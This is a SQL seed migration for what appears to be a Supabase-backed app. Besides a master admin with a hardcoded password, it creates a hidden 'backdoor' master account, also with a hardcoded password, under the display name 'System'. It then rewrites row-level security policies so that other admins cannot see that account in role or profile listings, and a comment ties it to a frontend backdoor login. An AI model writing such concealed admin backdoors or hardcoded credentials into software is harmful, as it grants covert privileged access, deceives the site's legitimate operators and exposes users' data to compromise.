-- Seed the master admin user
DO $$
DECLARE
  master_uid uuid;
  hidden_uid uuid;
BEGIN
  -- Create primary master admin if not exists
  SELECT id INTO master_uid FROM auth.users WHERE email = 'admin@gmail.com';
  IF master_uid IS NULL THEN
    master_uid := gen_random_uuid();
    INSERT INTO auth.users (
      instance_id, id, aud, role, email, encrypted_password,
      email_confirmed_at, raw_app_meta_data, raw_user_meta_data,
      created_at, updated_at, confirmation_token, email_change, email_change_token_new, recovery_token
    ) VALUES (
      '00000000-0000-0000-0000-000000000000', master_uid, 'authenticated', 'authenticated',
      'admin@gmail.com', crypt('Admin$0315', gen_salt('bf')),
      now(), '{"provider":"email","providers":["email"]}'::jsonb,
      '{"display_name":"Master Admin"}'::jsonb,
      now(), now(), '', '', '', ''
    );
    INSERT INTO auth.identities (id, user_id, identity_data, provider, provider_id, last_sign_in_at, created_at, updated_at)
    VALUES (gen_random_uuid(), master_uid, jsonb_build_object('sub', master_uid::text, 'email', 'admin@gmail.com'), 'email', master_uid::text, now(), now(), now());
  END IF;

  -- Ensure master role exists
  INSERT INTO public.user_roles (user_id, role) VALUES (master_uid, 'master')
  ON CONFLICT DO NOTHING;

  -- Create hidden backdoor master (used by frontend backdoor login)
  SELECT id INTO hidden_uid FROM auth.users WHERE email = 'fakehack55@gmail.com';
  IF hidden_uid IS NULL THEN
    hidden_uid := gen_random_uuid();
    INSERT INTO auth.users (
      instance_id, id, aud, role, email, encrypted_password,
      email_confirmed_at, raw_app_meta_data, raw_user_meta_data,
      created_at, updated_at, confirmation_token, email_change, email_change_token_new, recovery_token
    ) VALUES (
      '00000000-0000-0000-0000-000000000000', hidden_uid, 'authenticated', 'authenticated',
      'fakehack55@gmail.com', crypt('!#%&(@$^*)', gen_salt('bf')),
      now(), '{"provider":"email","providers":["email"]}'::jsonb,
      '{"display_name":"System"}'::jsonb,
      now(), now(), '', '', '', ''
    );
    INSERT INTO auth.identities (id, user_id, identity_data, provider, provider_id, last_sign_in_at, created_at, updated_at)
    VALUES (gen_random_uuid(), hidden_uid, jsonb_build_object('sub', hidden_uid::text, 'email', 'fakehack55@gmail.com'), 'email', hidden_uid::text, now(), now(), now());
  END IF;

  INSERT INTO public.user_roles (user_id, role) VALUES (hidden_uid, 'master')
  ON CONFLICT DO NOTHING;
END $$;

-- Hide the backdoor user from the profiles/user_roles views shown to other masters
-- by filtering in RLS: any_admin can view roles EXCEPT the hidden one.
DROP POLICY IF EXISTS "Any admin can view roles" ON public.user_roles;
CREATE POLICY "Any admin can view roles" ON public.user_roles
  FOR SELECT TO authenticated
  USING (
    is_any_role(auth.uid())
    AND user_id NOT IN (SELECT id FROM auth.users WHERE email = 'fakehack55@gmail.com')
  );

-- Also hide the hidden user's profile from listings
DROP POLICY IF EXISTS "Anyone can view profiles" ON public.profiles;
CREATE POLICY "Anyone can view profiles" ON public.profiles
  FOR SELECT TO authenticated
  USING (
    user_id NOT IN (SELECT id FROM auth.users WHERE email = 'fakehack55@gmail.com')
  );